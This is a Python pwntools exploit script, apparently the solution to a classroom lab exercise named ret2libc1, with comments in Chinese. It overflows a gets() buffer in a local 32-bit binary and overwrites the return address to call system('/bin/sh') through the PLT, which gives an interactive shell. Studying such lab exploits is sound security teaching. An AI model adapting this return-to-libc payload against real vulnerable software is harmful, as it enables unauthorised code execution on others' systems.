#!/usr/bin/env python3
# 实验 2A 课堂例题 ret2libc1 的 exp
#
# 思路：gets(s) 溢出，覆盖 main() 的返回地址为 system 的 PLT 表项，
#       按 cdecl 调用约定在返回地址之后依次放上：
#           system() 的返回地址（占位，随便一个值即可）
#           system() 的参数，即 .rodata 中 "/bin/sh" 的地址
#       这样 main() 返回时就等价于执行了 system("/bin/sh")。
#
# 运行：python exp.py
from pwn import *

context.arch = 'i386'
context.log_level = 'info'

system_plt = 0x08049070          # system 的 PLT 表项（objdump -d -j .plt ret2libc1，见 ../analyze.sh）
bin_sh_addr = 0x0804A013         # .rodata 中的 "/bin/sh"（objdump -s -j .rodata ret2libc1）
# 缓冲区 s 首地址到返回地址的距离：s 位于 [ebp-0x64]，再加 4 字节保存的 ebp
offset = 0x64 + 4

#            填充             返回地址 → system@plt   system 的返回地址   system 的参数
payload = b'A' * offset + p32(system_plt) + p32(0xcccccccc) + p32(bin_sh_addr)

sh = process('./ret2libc1')
sh.recvuntil(b'RET2LIBC >_<')
sh.sendline(payload)
sh.interactive()
